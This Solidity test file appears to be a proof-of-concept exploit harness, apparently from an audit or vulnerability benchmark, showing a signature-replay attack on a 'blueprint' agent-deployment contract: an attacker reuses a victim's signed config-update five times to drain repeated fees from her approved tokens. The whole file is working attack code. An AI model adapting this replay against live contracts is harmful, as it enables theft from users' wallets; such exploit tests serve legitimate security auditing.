// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L03_r1 is ExhibitHarness {
    address alice;
    address bob;
    uint256 constant FEE = 100e18;

    function exploit() internal override {
        alice = vm.addr(0xA11CE);
        bob = vm.addr(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        _attack();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(alice);
        blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "https://server", address(mockToken)
        );
    }

    function _attack() private {
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(alice);
        string memory cfg = "updated-config";
        bytes memory sig = _sign(projectId, cfg);

        uint256 beforeBal = mockToken.balanceOf(alice);
        vm.startPrank(bob);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, cfg, sig
            );
        }
        vm.stopPrank();

        assertEq(beforeBal - mockToken.balanceOf(alice), 5 * FEE, "replay did not drain victim");
    }

    function _sign(bytes32 pid, string memory cfg) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
